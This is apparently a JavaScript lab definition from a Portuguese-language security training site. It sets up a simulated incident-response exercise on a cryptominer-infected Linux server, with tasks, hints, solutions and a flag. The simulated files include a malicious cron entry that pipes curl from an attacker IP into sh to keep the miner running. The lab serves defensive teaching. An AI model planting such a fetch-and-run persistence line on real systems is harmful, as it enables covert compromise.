/* Cyber Visual — data/labs/processos.js
   Lab 4 do módulo Linux: processos, rede e persistência (ps, ss, cron, kill, rm). Primeira resposta a incidente.
   Formato: ver data/labs/terminal.js. */
window.LABS = window.LABS || [];
window.LABS.push({
  id: 'processos', mod: 'linux', n: 4,
  title: 'Processos, rede e persistência',
  lede: 'A CPU do srv-web está em 100% há horas. Descubra o processo culpado, para onde ele fala, como ele volta sozinho e tire o invasor da máquina.',
  min: 20, lvl: 'Intermediário',
  cmds: ['ps aux', 'ss -tunap', 'ls /etc/cron.d', 'kill', 'sudo rm -r'],
  cfg: {
    user: 'ana', host: 'srv-web', sudo: true,
    users: {
      ana: { uid: 1000, groups: ['ana', 'adm', 'sudo'], home: '/home/ana' },
      'www-data': { uid: 33, groups: ['www-data'], home: '/var/www' }
    },
    procs: [
      { pid: 1, ppid: 0, user: 'root', cpu: 0.0, mem: 0.6, vsz: 22436, rss: 13184, stat: 'Ss', cmd: '/sbin/init', start: '01:12', time: '0:03' },
      { pid: 640, user: 'root', cpu: 0.0, mem: 0.1, vsz: 6824, rss: 2688, stat: 'Ss', cmd: '/usr/sbin/cron -f', start: '01:12' },
      { pid: 812, user: 'root', cpu: 0.0, mem: 0.4, vsz: 12020, rss: 8064, stat: 'Ss', cmd: 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups', start: '01:12' },
      { pid: 901, user: 'root', cpu: 0.0, mem: 0.1, vsz: 55228, rss: 1712, stat: 'Ss', cmd: 'nginx: master process /usr/sbin/nginx -g daemon on; master_process on;', start: '01:12' },
      { pid: 902, ppid: 901, user: 'www-data', cpu: 0.3, mem: 0.3, vsz: 56140, rss: 6656, cmd: 'nginx: worker process', start: '01:12', time: '0:41' },
      { pid: 1176, ppid: 812, user: 'ana', cpu: 0.0, mem: 0.3, vsz: 14708, rss: 6904, cmd: 'sshd: ana@pts/0', start: '09:02' },
      { pid: 1177, ppid: 1176, user: 'ana', cpu: 0.0, mem: 0.2, vsz: 8728, rss: 5376, stat: 'Ss', cmd: '-bash', tty: 'pts/0', start: '09:02' },
      { pid: 4242, user: 'www-data', cpu: 97.8, mem: 3.1, vsz: 2459340, rss: 62720, cmd: '/tmp/.k/kworkerd -o 198.51.100.23:4444 --threads=4', start: '03:15', time: '351:07', stat: 'Rl' }
    ],
    socks: [
      { p: 'tcp', st: 'LISTEN', l: '0.0.0.0:22', pid: 812 },
      { p: 'tcp', st: 'LISTEN', l: '0.0.0.0:80', pid: 901 },
      { p: 'tcp', st: 'LISTEN', l: '0.0.0.0:443', pid: 901 },
      { p: 'tcp', st: 'ESTAB', l: '10.0.20.5:22', r: '10.0.50.12:40122', pid: 1176 },
      { p: 'tcp', st: 'ESTAB', l: '10.0.20.5:51514', r: '198.51.100.23:4444', pid: 4242 }
    ],
    dirs: { '/tmp/.k': { owner: 'www-data', mode: '755' }, '/var/www': { owner: 'www-data', mode: '755' } },
    files: {
      '/tmp/.k/kworkerd': { c: 'ELF (minerador de criptomoeda)', owner: 'www-data', mode: '755', size: 8361472 },
      '/tmp/.k/config.json': { c: '{ "pool": "198.51.100.23:4444", "threads": 4 }\n', owner: 'www-data' },
      '/etc/cron.d/certbot': '# renova os certificados TLS\n0 */12 * * * root certbot -q renew\n',
      '/etc/cron.d/sysupdate': '*/5 * * * * www-data curl -fsSL http://198.51.100.23/k.sh | sh\n',
      '/etc/cron.d/e2scrub_all': '30 3 * * 0 root /usr/lib/e2fsprogs/e2scrub_all_cron\n',
      '/home/ana/chamado.txt': 'Chamado #4471: srv-web lento desde a madrugada, CPU em 100%.\n'
    }
  },
  tasks: [
    { t: 'Listar os processos', sol: 'ps aux',
      d: 'Todo programa rodando é um <b>processo</b>, com um número (<b>PID</b>) e um dono. <code>ps aux</code> lista todos, com o uso de CPU e memória. Procure o que está consumindo quase toda a CPU e repare no usuário e no caminho dele. Dica: o nome imita o <b>kworker</b>, uma tarefa do próprio kernel, mas as tarefas do kernel aparecem entre colchetes (<code>[kworker/0:1]</code>) e nunca rodam de um arquivo em <code>/tmp</code>.',
      hint: 'ps aux',
      ok: c => c.ok && /^ps\b.*(aux|-ef|-e)/.test(c.line) },
    { t: 'Para onde ele fala?', sol: 'sudo ss -tunap',
      d: '<code>ss</code> mostra portas abertas e conexões. <code>-t</code> TCP, <code>-u</code> UDP, <code>-n</code> números em vez de nomes, <code>-a</code> todas, <code>-p</code> o processo de cada uma. Sem root, as conexões aparecem, mas a coluna do processo só mostra os <i>seus</i>; com <code>sudo ss -tunap</code> você vê o processo de todas.',
      hint: 'sudo ss -tunap',
      ok: c => c.ok && /^(sudo )?(ss|netstat)\b/.test(c.line) && /198\.51\.100\.23/.test(c.out) },
    { t: 'Como ele volta?', sol: 'cat /etc/cron.d/sysupdate',
      d: 'Matar o processo não basta se algo o reinicia. Um lugar clássico de <b>persistência</b> é o cron. Liste <code>ls /etc/cron.d</code> e leia o arquivo que não parece do sistema com <code>cat</code>.',
      hint: 'ls /etc/cron.d e depois cat /etc/cron.d/sysupdate',
      ok: c => c.ok && /^cat \/etc\/cron\.d\/sysupdate$/.test(c.line) },
    { t: 'Parar o processo', sol: 'sudo kill -9 4242',
      d: 'Contenção: encerre o processo com <code>kill</code> e o PID que você viu no <code>ps</code>. Sem número, o <code>kill</code> só pede para o programa encerrar (sinal SIGTERM, que ele pode ignorar); <code>-9</code> (SIGKILL) força o fim na hora. O processo é do <b>www-data</b>, então precisa de <code>sudo</code>. Num incidente de verdade, antes disso você guardaria evidências (memória, lista de processos e conexões).',
      hint: 'sudo kill -9 4242',
      ok: c => !c.sh.procs.some(p => p.pid === 4242) },
    { t: 'Cortar a persistência', sol: 'sudo rm /etc/cron.d/sysupdate',
      d: 'Erradicação, parte 1: apague a tarefa agendada maliciosa com <code>sudo rm</code>. Sem isso, em 5 minutos o cron baixaria e rodaria o minerador de novo.',
      hint: 'sudo rm /etc/cron.d/sysupdate',
      ok: c => !c.sh.exists('/etc/cron.d/sysupdate') },
    { t: 'Apagar os arquivos do invasor', sol: 'sudo rm -r /tmp/.k',
      d: 'Erradicação, parte 2: a pasta oculta <code>/tmp/.k</code> guarda o minerador e a configuração. Para apagar uma pasta e tudo dentro dela, use <code>rm -r</code>. Num caso real, antes você guardaria uma cópia dos arquivos e o hash deles (<code>sha256sum</code>) como evidência.',
      hint: 'sudo rm -r /tmp/.k',
      ok: c => !c.sh.exists('/tmp/.k') },
    { t: 'Enviar a flag', sol: 'submit CV{198.51.100.23}', flag: true,
      d: 'Para bloquear no firewall e avisar o time, informe o IP do servidor do atacante (o C2: é de lá que o cron baixa o script e é com ele que o minerador fala): <code>submit CV{IP}</code>.',
      hint: 'Está no comando do processo, na conexão do ss e no cron.',
      ok: c => c.flag === 'CV{198.51.100.23}' }
  ],
  end: 'Você fez uma resposta a incidente em miniatura: <b>identificou</b> o processo (<code>ps</code>), achou o <b>C2</b> (<code>ss</code>), descobriu a <b>persistência</b> (cron), fez a <b>contenção</b> (<code>kill</code>) e a <b>erradicação</b> (<code>rm</code>). Faltaria descobrir como o atacante entrou (o usuário www-data indica uma falha no site) e como ele virou root, já que só o root grava em <code>/etc/cron.d</code>; depois, corrigir e monitorar. A lição Resposta a incidentes mostra o ciclo completo.'
});
